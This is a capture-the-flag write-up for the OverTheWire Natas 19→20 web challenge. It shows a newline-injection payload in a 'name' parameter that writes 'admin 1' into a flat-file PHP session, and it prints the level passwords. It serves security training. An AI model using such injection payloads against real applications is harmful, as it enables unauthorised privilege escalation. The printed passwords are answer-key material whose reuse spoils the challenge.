---
title: "OverTheWire Natas — Level 19 → 20"
description: "A step by step tutorial for OverTheWire Natas Level 19 → 20."
pubDate: "2024-04-05"
slug: "overTheWire-Natas-Level-19-to-20"
category: "Web"
series: "natas"
seriesOrder: 20
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "cookies-sessions", "auth-bypass"]
officialUrl: "https://overthewire.org/wargames/natas/natas20.html"
comments: true
readingTime: 2
---

## Login

URL: [http://natas20.natas.labs.overthewire.org](http://natas20.natas.labs.overthewire.org)
Credentials: **natas19:p5mCvP7GS2K6Bmt3gqhM2Fc1A5T8MVyw**

```bash
# Using curl (optional):
curl -u natas19:p5mCvP7GS2K6Bmt3gqhM2Fc1A5T8MVyw 
  http://natas20.natas.labs.overthewire.org/
```

![homepage](/assets/images/natas/level-19-to-20/homepage.jpg)

---

## Task

This level uses a **custom session handler** that stores session data in flat files.
Our goal: exploit how it writes values to inject `admin 1` into the session.

---

## A little bit of Theory

From the code:

```php
foreach($_SESSION as $key => $value) {
    $data .= "$key $value\n";
}
```

* Each key/value is written to the session file with a **newline separator**.
* When the file is reloaded, those lines are split back into `$_SESSION` variables.

This allows us to smuggle in arbitrary session values using **newline injection**.

The condition for credentials:

```php
if ($_SESSION["admin"] == 1) {
   // print password
}
```

So if we can force a line `admin 1` into the session, we escalate to admin.

---

## Solution

### Step 1: Turn on debug

Visit:

```
http://natas20.natas.labs.overthewire.org/index.php?debug
```

Enter a name like `natas`, submit → you’ll see debug output showing how the session file is written.


![debug](/assets/images/natas/level-19-to-20/debug.jpg)

---

### Step 2: Inject a newline

We send a specially crafted `name` parameter:

```
admin%0Aadmin%201
```

* `%0A` → newline
* `%20` → space

So the full URL:

```
http://natas20.natas.labs.overthewire.org/index.php?debug&name=admin%0Aadmin%201
```

Now the session file looks like:

```
name admin
admin 1
```

When read, this sets `$_SESSION["admin"] = 1`.

---

### Step 3: Profit 🎉

Reload the page → you’ll see the credentials for **natas21**.

![owned](/assets/images/natas/level-19-to-20/owned.jpg)

---

## Password

```
BPhv63cKE1lkQl04cE5CuFTzXe15NfiH
```

---

## Troubleshooting

* **Still not admin?** → Double-check the encoding (`%0A` for newline, `%20` for space).
* **No debug output?** → Make sure you added `?debug` to the URL.
* **Session not updating?** → Refresh or clear cookies to force reload.

---

**Boom 🎉** You just exploited a **newline injection in custom session storage** to escalate to admin and recover the next password.

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
